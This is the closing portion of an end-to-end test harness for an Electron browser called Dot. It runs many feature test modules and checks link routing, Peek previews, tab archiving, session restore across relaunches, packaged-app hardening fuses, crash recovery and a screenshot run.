  try { await require(APP + '/test/e2eWave3Guard.js')({ S, check, until, sleep, tabs, W, loaded, P0, mainExports, invoke }); } catch (e) { check('Wave 3 guard checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave3Ai.js')({ S, check, until, sleep, tabs, W, loaded, P0, mainExports, invoke }); } catch (e) { check('Wave 3 recall and AI checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave4Layout.js')({ check, until, tabs, W, loaded, P0, mainExports, invoke }); } catch (e) { check('Wave 4 Layout checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave4Sources.js')({ check, until, tabs, W, loaded, P0, mainExports, invoke }); } catch (e) { check('Sources checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave4Local.js')({check,until,tabs,W,loaded,P0,mainExports,invoke,shell,base:BASE}); } catch(e) { check('Wave 4 Local checks ran to the end',false,e.stack); }
  try { await require(APP + '/test/e2eWave5Base.js')({ check, until, tabs, W, loaded, P0, invoke, base: BASE }); } catch (e) { check('Wave 5 Base checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave5Listen.js')({ check, until, tabs, W, loaded, P0, invoke, mainExports, base: BASE }); } catch (e) { check('Wave 5 Listen checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave5Image.js')({ check, until, tabs, W, loaded, P0, S, mainExports, invoke }); } catch (e) { check('Wave 5 Image checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eWave5Voice.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('Wave 5 Voice checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Tabs.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Tabs checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Spaces.js')({ check, until, tabs, loaded, P0, mainExports, base: BASE }); } catch (e) { check('W6 Spaces checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Downloads.js')({ check, until, tabs, W, loaded, P0, S, invoke, mainExports }); } catch (e) { check('W6 Downloads checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Browse.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Browse checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Chat.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Chat checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Performance.js')({ S, check, until, P0, mainExports }); } catch (e) { check('W6 Performance checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6QuickSettings.js')({ S, check, until, tabs, loaded, P0 }); } catch (e) { check('W6 Quick settings checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Widget.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Widget checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Mem.js')({ check, until, tabs, P0, mainExports, invoke }); } catch (e) { check('W6 Mem checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Aiset.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Aiset checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Reasoning.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 reasoning checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Sched.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Schedules checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6SchedPanel.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Schedules panel checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Copy.js')({ check, until, tabs, loaded }); } catch (e) { check('W6 Copy checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Steps.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W6 Steps checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6Markdown.js')({ S, check, until, P0, mainExports }); } catch (e) { check('W6 Markdown checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7ChatTabs.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Chat tabs checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW6ChatUi.js')({ check, until, tabs, loaded, P0, invoke, base: BASE }); } catch (e) { check('W6 Chat UI checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7Wview.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Wview checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7Wcar.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Wcar checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7Polish.js')({ check, until, P0, mainExports }); } catch (e) { check('W7 Polish checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7Dl.js')({ S, check, until, tabs, loaded, P0, mainExports }); } catch (e) { check('W7 Downloads checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7LabClean.js')({ check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Lab cleanup checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7YesCards.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Yes cards checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7Restyle.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W7 Restyle checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8Widgets.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 widget design checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW7Stuck.js')({ S, check, until, tabs, loaded, P0, mainExports }); } catch (e) { check('W7 Stuck checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8Ctx.js')({ S, check, until, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Ctx checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8Restyle.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Restyle checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8TabsRead.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Tabs read checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8Mention.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Mention checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8Google.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Google checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eW8ChatView.js')({ S, check, until, tabs, loaded, P0, mainExports, invoke }); } catch (e) { check('W8 Chatview checks ran to the end', false, e.stack); }
  if (stopAt('w6')) return finish();
  // outside agents: the real bridge (bin/dot-mcp.js) <-> the socket <-> a test-mode Dot: approve, ghost tools, login, revoke
  const mcp = await child(['mcp-server.js'], {}, 100000);
  let mcpOut = null; try { mcpOut = JSON.parse(mcp.out.trim().split('\n').pop()); } catch {}
  check('MCP bridge end to end (approve, ghost tools, no secrets or payments, revoke)', mcp.code === 0 && !!mcpOut && mcpOut.ok === true && mcpOut.failed.length === 0,
    mcpOut || mcp.out.slice(-300) + mcp.err.slice(-300));

  // --- packaged paths (14.9): pages stay in the app, the start page comes from Resources/site
  // Electron run as plain Node has a resourcesPath and no defaultApp, like the packaged app
  const pp = await child(['-e', `process.stdout.write(JSON.stringify({ ...require('./paths'), rp: process.resourcesPath }))`], { ELECTRON_RUN_AS_NODE: '1' }, 20000);
  let P = null; try { P = JSON.parse(pp.out); } catch {}
  check('paths resolve in packaged mode', !!P && P.PACKAGED === true && !!P.rp && P.HOME_FILE === path.join(P.rp, 'site', 'road.html')
    && P.SETTINGS_FILE === path.join(APP, 'pages', 'settings.html') && P.BLOCKLIST_FILE === path.join(APP, 'data', 'blocklist.txt'), P || pp.err.slice(-300));
  const built = path.join(APP, 'dist', process.arch === 'arm64' ? 'mac-arm64' : 'mac', 'Dot.app', 'Contents', 'MacOS', 'Dot');
  // pass 4.5: the packaged Dot.app is never launched by a test (owner's rule: it would run under the real account); only its fuses are read.
  if (fs.existsSync(built)) {
    // RunAsNode off, cookie encryption on, NODE_OPTIONS off, --inspect off, asar integrity on, app only from the asar. The
    // file:// extra rights stay on: without them the bar, settings and error pages cannot load from inside app.asar.
    const wire = await require('@electron/fuses').getCurrentFuseWire(path.dirname(path.dirname(path.dirname(built)))).catch(e => ({ error: e.message }));
    const want = { 0: 48, 1: 49, 2: 48, 3: 48, 4: 49, 5: 49 }; // 48 = off, 49 = on
    check('the built Dot.app has the hardening fuses', Object.entries(want).every(([k, v]) => wire[k] === v), wire);
  }

  check('no shell console errors (CSP etc.)', !consoleMsgs.some(m => /refused|violat|error/i.test(m)), consoleMsgs);

  // --- a crashed settings page or bar comes back by itself (a dead full-window overlay would block every click)
  r = await S(`dot.settings.open()`); const ST = r.id; await loaded(ST);
  W(ST).forcefullyCrashRenderer();
  check('a crashed settings page reloads', !!await until(async () => { const w = W(ST); return !!w && !w.isCrashed() && !w.isLoading()
    && await w.executeJavaScript(`typeof dotInternal === 'object'`); }, 8000));
  tabs.close(ST);
  await S(`dot.ui.overlay(true)`); await until(() => shellH() > 400);
  shell.forcefullyCrashRenderer();
  check('a crashed bar reloads at bar height with its tabs', !!await until(async () => !shell.isCrashed() && shellH() === BAR_H
    && await S(`document.querySelectorAll('#tabs .tab:not(.leaving)').length`) === tabs.list().tabs.length, 10000));

  try { await require(APP + '/test/e2eR4.js')({ check, until, sleep, P0, mainExports, invoke, base: BASE }); } catch (e) { check('phase R4 checks ran to the end', false, e.stack); }
  try { await require(APP + '/test/e2eTitles.js')({ check, until, P0, mainExports }); } catch (e) { check('chat title checks ran to the end', false, e.stack); }

  try { await require(APP + '/test/e2eF.js')({ check, until, P0, mainExports, invoke, base: BASE }); } catch (e) { check('phase F checks ran to the end', false, e.stack); }

  // --- Wave 2: local fixtures only; every surface remains in hidden windows.
  try {
    const nav = require('./navigation'), archived = require('./archived-tabs'), cfg = require('./settings-store').of(P0);
    const wr = mainExports.windowOf(P0), m = wr.tabs, source = m.activeId(), made = [], originalLinks = cfg.get('links'), originalNav = cfg.get('navigation');
    const sourceSpace = m.currentSpace(), routeUrl = new URL(BASE + '/next?route'); routeUrl.hostname = 'route.test';
    let routingProfile;
    try {
      cfg.set('links', { rules: [{ domain: 'route.test', space: WORK }, { domain: 'test', space: sourceSpace }] });
      profiles.setLast(P0);
      const before = new Set(m.resourceTabs().map(t => t.id));
      app.emit('open-url', { preventDefault() {} }, routeUrl.href);
      check('C1 open-url uses the first matching rule and target space', !!await until(() => m.resourceTabs().find(t => !before.has(t.id) && t.space === WORK && t.url === routeUrl.href)));
      made.push(...m.resourceTabs().filter(t => !before.has(t.id)).map(t => t.id));
      const count = m.resourceTabs().length;
      app.emit('second-instance', {}, ['Dot', '--profile=' + P0.id, routeUrl.href], APP);
      check('C1 second-instance URLs use the same router', !!await until(() => m.resourceTabs().length === count + 1));
      made.push(...m.resourceTabs().filter(t => !before.has(t.id) && !made.includes(t.id)).map(t => t.id));
      const set = m.openSettings(); made.push(set); const sw = m.wcOf(set);
      await until(() => !sw.isLoading() && sw.executeJavaScript(`!!document.getElementById('linkDomain')`));
      const beforeTest = m.resourceTabs().length;
      await sw.executeJavaScript(`openSettingsSection('links');document.getElementById('linkTestUrl').value=${JSON.stringify(routeUrl.href)};document.getElementById('linkTestForm').requestSubmit();true`);
      check('C1 Settings test reports the target without opening a URL', await sw.executeJavaScript(`document.getElementById('linkTestResult').textContent.includes('Tab')`) && m.resourceTabs().length === beforeTest);
      const created = await profiles.create({ name: 'Routing check' }); routingProfile = profiles.get(created.id);
      profiles._setTouchId(async () => true); await profiles.setLocked(routingProfile.id, true); profiles._setTouchId(async () => false);
      cfg.set('links', { rules: [{ domain: 'route.test', profile: routingProfile.id }] });
      const locked = await nav.openLink(m, routeUrl.href);
      check('C1 locked routing refuses declined Touch ID before opening target stores', locked.error === 'locked' && !mainExports.windowOf(routingProfile) && !fs.existsSync(path.join(routingProfile.dir, 'settings.json')));
      profiles._setTouchId(async () => true);
      check('C1 routing opens a locked profile after injected Touch ID', (await nav.openLink(m, routeUrl.href)).ok && !!mainExports.windowOf(routingProfile));
      cfg.set('links', { rules: [] });
      const page = m.create({ url: BASE + '/wave2' }); made.push(page); const wc = m.wcOf(page);
      await until(() => !wc.isLoading() && wc.getURL() === BASE + '/wave2');
      // A hidden test window gets no page pointer or wheel input from Chromium, so the isolated Shift-click and wheel
      // collector (navigation-page.js) is covered by test/wave2-nav.js; here main's path from a collected Peek on.
      nav.peekLink(m, BASE + '/next?peek', m.spaceOf(page));
      check('C2 a collected Shift-click opens a separate Peek view', !!await until(() => nav.state(wr).peek));
      let preview = nav.state(wr).peek;
      check('C2 Peek shares its tab session and has no tab or agent identity', !!preview && preview.view.webContents.session === wc.session && m.idOf(preview.view.webContents) == null && !m.owns(preview.view.webContents));
      if (preview) {
        await until(() => !preview.view.webContents.isLoading()); await preview.view.webContents.executeJavaScript('window.previewMarker=42;true');
        const promoted = await invoke('navigation:promote', wr.navigationView.webContents); made.push(promoted.id);
        check('C2 Open as tab preserves the live preview page', promoted.ok && await m.wcOf(promoted.id).executeJavaScript('window.previewMarker===42'));
      }
      m.activate(page);
      const menu = require('./nav-extras').contextMenuItems(page, { linkURL: BASE + '/next?context-peek' }, P0);
      menu.find(i => i.label === 'Peek link').click();
      check('C2 page menu opens Peek and Esc closes it', !!nav.state(wr).peek);
      nav.state(wr).peek?.view.webContents.sendInputEvent({ type: 'keyDown', keyCode: 'Escape' });
      check('C2 Escape closes Peek', !!await until(() => !nav.state(wr).peek));
      cfg.set('links', { rules: [{ domain: 'route.test', target: 'peek' }] });
      await nav.external(P0, routeUrl.href);
      check('C2 external Peek target uses the rule', !!nav.state(wr).peek); await invoke('navigation:close', wr.navigationView.webContents);
      cfg.set('links', { rules: [{ domain: 'route.test', space: WORK }] });
      const opened = new Set(m.resourceTabs().map(t => t.id));
      require('./nav-extras').contextMenuItems(page, { linkURL: routeUrl.href }, P0).find(i => i.label === 'Open link in new tab').click();
      check('C1 a page new-tab menu uses routing', !!await until(() => m.resourceTabs().find(t => !opened.has(t.id) && t.space === WORK)));
      made.push(...m.resourceTabs().filter(t => !opened.has(t.id)).map(t => t.id));
      m.activate(page);
      const popBefore = new Set(m.resourceTabs().map(t => t.id));
      for (const type of ['mouseDown', 'mouseUp']) wc.sendInputEvent({ type, x: 450, y: 250, button: 'left', clickCount: 1 });
      await sleep(150);
      await wc.executeJavaScript(`window.open(${JSON.stringify(routeUrl.href)});true`);
      check('C1 target-blank page links use routing', !!await until(() => m.resourceTabs().find(t => !popBefore.has(t.id) && t.space === WORK)));
      made.push(...m.resourceTabs().filter(t => !popBefore.has(t.id)).map(t => t.id));
      cfg.set('links', { rules: [] }); m.activate(page);
      const oldAt = Date.now() - 13 * 3600000, idleUrl = BASE + '/next?archived-coast';
      const idle = m.create({ url: idleUrl, space: WORK, activate: false, lazy: true, lastUsedAt: oldAt });
      const pinned = m.create({ url: BASE + '/next?archive-pinned', activate: false, lazy: true, lastUsedAt: oldAt }); made.push(pinned); m.pin(pinned, true);
      cfg.set('navigation', { archiveHours: 12, swipe: true });
      check('C2 auto-archive closes idle tabs while pins remain', archived.tick(m) === 1 && !m.has(idle) && m.has(pinned));
      const saved = archived.of(P0).search('archived-coast')[0];
      const suggestions = await invoke('omni:suggest', wr.shellView.webContents, { text: 'archived-coast' });
      check('C2 archived tabs are searchable from the bar', !!saved && suggestions.items.some(t => t.kind === 'archived' && t.archiveId === saved.id));
      const restored = require('./nav-extras').reopen(P0); made.push(restored);
      check('C2 Cmd-Shift-T restores an archived URL and its space once', m.spaceOf(restored) === WORK && !archived.of(P0).has(saved.id) && m.resourceTabs().find(t => t.id === restored)?.url === idleUrl);
      m.activate(page); await nav.capture(wr, page);
      await invoke('navigation:hover', wr.shellView.webContents, { id: page, rect: { x: 90, y: 0, width: 160, height: 35 } });
      await sleep(250); check('C13 hover waits before showing a card', nav.state(wr).mode !== 'hover');
      // a hidden window cannot capture pixels ("display surface not available"); the card shows whatever the cache holds
      check('C13 hover card includes cached pixels and domain', !!await until(() => nav.state(wr).mode === 'hover' && nav.state(wr).info.domain === '127.0.0.1' && nav.state(wr).info.image === (nav.state(wr).cache.get(page) || null)));
      await invoke('navigation:hide-hover', wr.shellView.webContents);
      check('C13 web pages cannot invoke any new shell channels', (await invoke('navigation:promote', wc)).error === 'forbidden' && (await invoke('archived:list', wc)).error === 'forbidden');
      m.navigate(page, BASE + '/next?swipe'); await until(() => !wc.isLoading());
      // Collected wheels (the collector itself is in test/wave2-nav.js): past the threshold a swipe navigates back
      nav.wheel(wr, page, { deltaX: 180, deltaY: 0, allowed: true });
      check('C13 a horizontal trackpad gesture navigates back', !!await until(() => wc.getURL() === BASE + '/wave2'));
      const horizontalUrl = wc.getURL(); await until(() => !wc.isLoading());
      nav.wheel(wr, page, { deltaX: -220, deltaY: 0, allowed: false }); await sleep(450);
      check('C13 horizontal page scrollers retain the swipe', wc.getURL() === horizontalUrl);
      cfg.set('navigation', { ...cfg.get('navigation'), swipe: false }); nav.wheel(wr, page, { deltaX: -220, deltaY: 0, allowed: true }); await sleep(350);
      check('C13 swipe can be turned off', wc.getURL() === horizontalUrl);
      const incognito = require('./incognito'); await incognito.open(P0); const pi = incognito.childOf(P0), iw = mainExports.windowOf(pi);
      const result = await invoke('archived:list', iw.shellView.webContents);
      check('C2/C13 private windows refuse archives and thumbnail requests', result.error === 'incognito' && (await invoke('navigation:hover', iw.shellView.webContents, { id: iw.tabs.activeId(), rect: { x: 0, y: 0, width: 100, height: 30 } })).error === 'incognito');
      iw.win.close();
    } finally {
      nav.close(wr); cfg.set('links', originalLinks); cfg.set('navigation', originalNav);
      for (const id of made) if (m.has(id)) m.close(id, { quiet: true });
      if (m.has(source)) m.activate(source);
      if (routingProfile) { mainExports.windowOf(routingProfile)?.win.close(); await profiles.remove(routingProfile.id); }
      profiles._setTouchId(null);
    }
  } catch (e) { check('Wave 2 checks ran to the end', false, e.stack); }

  // --- session restore across a real relaunch (v2, per space): close the window for real (that saves), then a child run on the same folder
  for (const t of tabs.list().tabs.slice(1)) tabs.close(t.id); // home space: just its home tab
  await S(`dot.tabs.new(${JSON.stringify(BASE + '/')})`);
  r = await S(`dot.tabs.new(${JSON.stringify(BASE + '/next')})`);
  await S(`dot.tabs.activate(${r.id - 1})`);
  await until(() => S(`document.querySelector('.tab:not(.leaving)[aria-selected=true] .t')?.textContent === 'Fixture'`));
  r = await S(`dot.zoom.set('in')`); check('zoom in before the relaunch', r.ok && r.zoom === 110, r);
  await S(`dot.tabs.activate(${WK})`); // the work space is current when the window closes
  app.removeAllListeners('window-all-closed'); app.on('window-all-closed', () => {}); // keep the harness alive
  // the second profile's window (pass 4.5) closes first; each window saves its own profile's session
  const WB = PB && mainExports.windowOf(PB);
  if (WB) { const c2 = new Promise(res => WB.win.once('closed', res)); WB.win.close(); await c2; }
  const closed = new Promise(res => win.once('closed', res));
  win.close(); await closed;
  const saved = JSON.parse(fs.readFileSync(path.join(pdir, 'session.json'), 'utf8'));
  const basicSession = { ...saved, spaces: Object.fromEntries(Object.entries(saved.spaces).map(([name, state]) => [name, { ...state, tabs: state.tabs.map(t => { const { title, favicon, history, lastUsedAt, ...basic } = t; return basic; }) }])) };
  check('session.json v2 keeps layout while adding bounded navigation metadata', JSON.stringify(basicSession) === JSON.stringify({ v: 2, current: WORK, spaces: {
    home: { tabs: [{ url: 'dot://home', active: false }, { url: BASE + '/', active: true }, { url: BASE + '/next', active: false }] },
    [WORK]: { tabs: [{ url: 'dot://home', active: false }, { url: BASE + '/?work', active: true }] } } }), saved);
  check('session navigation contains URLs and titles only', Object.values(saved.spaces).flatMap(s => s.tabs).every(t => !t.history || t.history.entries.length <= 100 && t.history.entries.every(e => Object.keys(e).every(k => ['url', 'title'].includes(k)))));
  check('session.json is the profile\'s own, owner-only', (fs.statSync(path.join(pdir, 'session.json')).mode & 0o777) === 0o600 && !fs.existsSync(path.join(userData, 'session.json')));
  // pass D1 (25.8): a damaged filter-list cache falls back to the shipped lists in the relaunch child
  const engineBin = path.join(userData, 'Shared', 'adblock', 'engine.bin'), hadCache = fs.existsSync(engineBin);
  fs.mkdirSync(path.dirname(engineBin), { recursive: true }); fs.writeFileSync(engineBin, 'not an engine');
  const relaunch = await child(['e2e.js', '--relaunch-probe', '--profile=default'], { DOT_TEST_USER_DATA: userData }, 60000);
  let back = null; try { back = JSON.parse(relaunch.out.trim().split('\n').pop()); } catch {}
  const urls = s => back && back.spaces[s] && back.spaces[s].map(t => t.url), act = s => back && back.spaces[s] && (back.spaces[s].find(t => t.active) || {}).url;
  check('relaunch (--profile=default) opens that profile', !!back && back.profile === 'default' && back.windows === 1, back);
  check('relaunch restores both spaces in order', JSON.stringify(urls('home')) === JSON.stringify(['dot://home', BASE + '/', BASE + '/next'])
    && JSON.stringify(urls(WORK)) === JSON.stringify(['dot://home', BASE + '/?work']), back || relaunch.err.slice(-400));
  check('relaunch restores the active tabs and the current space', act('home') === BASE + '/' && act(WORK) === BASE + '/?work' && back.current === WORK, back);
  check('relaunch keeps the zoom per host', !!back && back.spaces.home[1].zoom === 110 && back.spaces.home[2].zoom === 110, back && back.spaces.home);
  check('relaunch loads only the active tab of a space; the rest load when shown', !!back && JSON.stringify(back.spaces.home.map(t => t.started)) === '[false,true,false]', back && back.spaces.home);
  check('a damaged filter-list cache falls back to the shipped lists', hadCache && !!back && back.blocker === 'shipped', back && back.blocker);
  check('31 an installed extension comes back after a relaunch, loaded and pinned', !!extId && !!back && back.extensions.loaded.includes(extId)
    && back.extensions.saved.some(x => x.id === extId && x.enabled && x.pinned), back && back.extensions);
  if (PB) { // pass 4.5: --profile=<id> opens that profile's own window, with its own tabs
    const rb = await child(['e2e.js', '--relaunch-probe', '--profile=' + PB.id], { DOT_TEST_USER_DATA: userData }, 60000);
    let bb = null; try { bb = JSON.parse(rb.out.trim().split('\n').pop()); } catch {}
    check('--profile=<id> opens the second profile with its own tabs restored', !!bb && bb.profile === PB.id && bb.windows === 1
      && JSON.stringify(bb.spaces.home && bb.spaces.home.map(t => t.url)) === JSON.stringify(['dot://home', BASE + '/?iso-b']), bb || rb.err.slice(-400));
    // pass D1 (25.5): test/e2eD1.js paired these two tabs at 40/60 before the window closed
    check('a split survives a relaunch, ratio and sides kept', !!bb && JSON.stringify(bb.spaces.home && bb.spaces.home.map(t => t.split && [t.split.side, t.split.ratio])) === '[["left",0.4],["right",0.4]]', bb && bb.spaces.home);
  }

  // ======================= pass 4.5 migration (17.5, 17.14): the old commits' own data, launched on copies =======================
  try { await require(APP + '/test/e2e45.js').migration({ check, child, sleep }); }
  catch (e) { check('migration checks ran to the end', false, e.stack); }

  // --- screenshot mode: a separate run that must write 318 PNGs (5 scenes at two sizes, 6 pass-3, 8 pass-4, 7 pass-4.5, 5 pass-4.6, 6 pass-5a, 8 pass-5b, 7 pass-5c, 5 pass-5d, 1 pass-5e, 6 pass-5f, 7 pass-D1, 6 pass-6, 6 tab-pass, 3 pass-FS, 2 extension, 2 autofill, 12 Phase A, 4 Phase B, 9 Phase C, 5 Phase D, 5 Phase E and 10 Phase F, 9 round-4 chat, 3 Phase 60, 4 restyle, 1 first-answer wait, 2 Wave 1 bar, 3 Wave 1 dashboard and 4 Wave 1 UI, 6 Wave 2 navigation, 8 Wave 2 keys, 7 Wave 2 apps, 4 Wave 3 guard, 6 Wave 3 AI and 4 Wave 3 import and 9 Wave 4 Layout and 6 Wave 4 Sources and 9 Wave 4 Local and 2 Wave 5 Base settings scenes and 7 Wave 5 Listen and 7 Wave 5 Image and 7 Wave 5 Voice and 9 W6 Tabs and 4 Wave 6 UI and 2 Wave 6 Spaces copy and 6 Wave 6 Downloads and 4 Wave 6 Browse and 4 Wave 6 Chat UI and 3 Wave 6 Memory and 3 Wave 6 AI settings and 1 reasoning picker and 6 Wave 6 Schedules scenes and 1 Wave 6 Widget scene and 4 Wave 7 Widget view scenes and 4 Wave 7 Carousel scenes and 1 Lab workspaces scene and 5 W7 Yes cards and 2 W7 Restyle and 6 W8 Widget design scenes and 1 W8 Restyle Compare scene and 1 W8 Mention scene and 1 W8 Google scene and 2 W8 Chatview scenes at the first)
  const shotDir = fs.mkdtempSync(path.join(os.tmpdir(), 'dot-e2e-shot-'));
  try {
    const shot = await child(['.', '--shot', shotDir], {}, 920000);
    let out = null; try { out = JSON.parse(shot.out.trim().split('\n').pop()); } catch {}
    const pngs = fs.readdirSync(shotDir).filter(f => f.endsWith('.png'));
    check('--shot exits 0 with 318 PNGs', shot.code === 0 && out && out.ok && out.files.length === 318 && pngs.length === 318
      && out.files.every(f => fs.statSync(f).size > 10000), out || shot.err.slice(-400));
  } finally { fs.rmSync(shotDir, { recursive: true, force: true }); }
  check('no uncaught main-process errors in the whole run', uncaught.length === 0, uncaught);
  server.close();
  const failed = results.filter(x => !x.ok).map(x => x.name);
  process.stdout.write(JSON.stringify({ ok: !failed.length, passed: results.length - failed.length, failed }) + '\n', () => realExit(failed.length ? 1 : 0));
}
// Child run: note which restored tabs started loading at launch, then show each once (so it loads and gets its zoom),
// and print every space's tabs, then exit.
if (PROBE) smokeP.then(async code => {
  const first = mainExports.firstWindow();
  tabs = first.tabs; // the launch window's (its --profile's) tab manager
  const all = tabs.listAll(), started = {};
  for (const [name, s] of Object.entries(all.spaces)) started[name] = s.tabs.map(t => { const w = tabs.wcOf(t.id); return !!w && (!!w.getURL() || w.isLoading()); });
  for (const s of Object.values(all.spaces)) for (const t of s.tabs) tabs.activate(t.id);
  await until(() => Object.values(tabs.listAll().spaces).every(s => s.tabs.every(t => !t.loading && tabs.wcOf(t.id).getURL())), 10000);
  await sleep(300);
  // the tab pass (27.4): pins and groups as restored (before the loop above expanded any collapsed group), and P's other windows
  const shape = l => Object.fromEntries(Object.entries(l.spaces).filter(([, s]) => s.tabs.length).map(([name, s]) => [name, {
    tabs: s.tabs.map(t => ({ url: t.url, pinned: !!t.pinned, group: t.group != null ? ((s.groups || []).find(g => g.id === t.group) || {}).name ?? null : null })),
    groups: (s.groups || []).map(g => ({ name: g.name, color: g.color, collapsed: g.collapsed })) }]));
  const layout = shape(all), others = mainExports.windowsOf(first.profile).filter(x => x !== first).map(x => shape(x.tabs.listAll()));
  const now = tabs.listAll(), spaces = {};
  for (const [name, s] of Object.entries(now.spaces)) if (s.tabs.length) {
    spaces[name] = s.tabs.map((t, i) => ({ url: t.url, active: t.id === all.spaces[name].activeId, zoom: t.zoom, started: started[name][i], split: t.split || null }));
  }
  const blocker = require(APP + '/blocker.js'); await until(() => blocker.status().source !== 'domains', 30000); // pass D1: which engine loaded
  const homeSes = require(APP + '/spaces.js').of(first.profile).sessionFor('home'), saved = require(APP + '/extensions.js').of(first.profile).items; // 31
  if (saved.length) await until(() => homeSes.extensions.getAllExtensions().length > 0, 10000);
  const extensions = { saved: saved.map(x => ({ id: x.id, enabled: x.enabled, pinned: x.pinned })), loaded: homeSes.extensions.getAllExtensions().map(e => e.id) };
  process.stdout.write(JSON.stringify({ code, current: all.current, spaces, layout, others, profile: first.profile.id, windows: BaseWindow.getAllWindows().length, blocker: blocker.status().source, extensions }) + '\n', () => realExit(0));
});
else if (TABS_PROBE) smokeP.then(async code => {
  let out = { ok: false, code };
  try { if (code === 0) out = { ok: true, ...(await require(APP + '/test/e2eTabs.js').quitProbe({ mainExports, until, base: process.env.DOT_TABS_BASE })) }; }
  catch (e) { out = { ok: false, error: String(e && e.stack || e) }; }
  setTimeout(() => realExit(3), 15000); // a quit that hangs
  process.stdout.write(JSON.stringify(out) + '\n', () => app.quit()); // a real quit: before-quit, then every window saves
});
else if (MIG_PROBE) smokeP.then(async code => {
  let out = { ok: false, code };
  try { if (code === 0) out = { ok: true, copies: migrationCopies, ...(await require(APP + '/test/e2e45.js').migrateProbe({ until })) }; }
  catch (e) { out = { ok: false, error: String(e && e.stack || e) }; }
  process.stdout.write(JSON.stringify(out) + '\n', () => realExit(0));
});
else {
  setTimeout(() => { process.stdout.write('{"ok":false,"error":"harness-timeout"}\n', () => realExit(2)); }, 1500000);
  main().catch(e => { process.stderr.write('harness crashed: ' + e.stack + '\n'); realExit(3); });
}
